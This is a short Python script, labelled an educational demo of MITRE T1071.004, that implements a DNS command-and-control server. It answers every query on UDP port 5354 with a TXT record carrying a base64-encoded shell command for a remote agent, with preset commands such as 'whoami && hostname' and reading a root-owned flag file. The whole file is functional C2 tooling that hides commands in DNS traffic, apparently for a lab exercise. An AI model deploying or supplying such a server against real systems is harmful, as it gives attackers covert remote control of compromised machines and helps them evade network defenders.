#!/usr/bin/env python3
"""
T1071.004 – DNS C2 Server (Educational Demo)
Encodes commands in DNS TXT record responses.
Agent queries for TXT records → gets base64-encoded commands.
Usage: sudo python3 dns_c2_server.py
"""
import socket, struct, base64, threading

PORT = 5354
COMMANDS = {
    "ping": "id",
    "whoami": "whoami && hostname",
    "getflag": "cat /root/.flags/flag.txt",
}
current_cmd = "id"

def build_txt_response(query_data, txt_data):
    """Build a minimal DNS TXT response"""
    txid = query_data[:2]
    flags = b'\x81\x80'
    qdcount = b'\x00\x01'
    ancount = b'\x00\x01'
    nscount = b'\x00\x00'
    arcount = b'\x00\x00'
    header = txid + flags + qdcount + ancount + nscount + arcount
    question = query_data[12:]
    qname_end = question.index(b'\x00')
    qname = question[:qname_end+1]
    qtype_qclass = b'\x00\x10\x00\x01'  # TXT IN
    pointer = b'\xc0\x0c'
    rtype = b'\x00\x10'
    rclass = b'\x00\x01'
    ttl = b'\x00\x00\x00\x1e'
    txt_encoded = base64.b64encode(txt_data.encode())
    rdata = bytes([len(txt_encoded)]) + txt_encoded
    rdlength = struct.pack('>H', len(rdata))
    return header + qname + qtype_qclass + pointer + rtype + rclass + ttl + rdlength + rdata

def run_server():
    global current_cmd
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(('0.0.0.0', PORT))
    print(f"[*] DNS C2 Server on UDP:{PORT}")
    print(f"[*] Current command: '{current_cmd}'")
    print(f"[*] Agent query: nslookup -type=TXT beacon.c2.local 127.0.0.1 -port={PORT}")
    while True:
        data, addr = s.recvfrom(512)
        try:
            response = build_txt_response(data, current_cmd)
            s.sendto(response, addr)
            print(f"  [beacon] {addr[0]} → sent: '{current_cmd}'")
        except Exception as e:
            print(f"  [err] {e}")

if __name__ == '__main__':
    run_server()
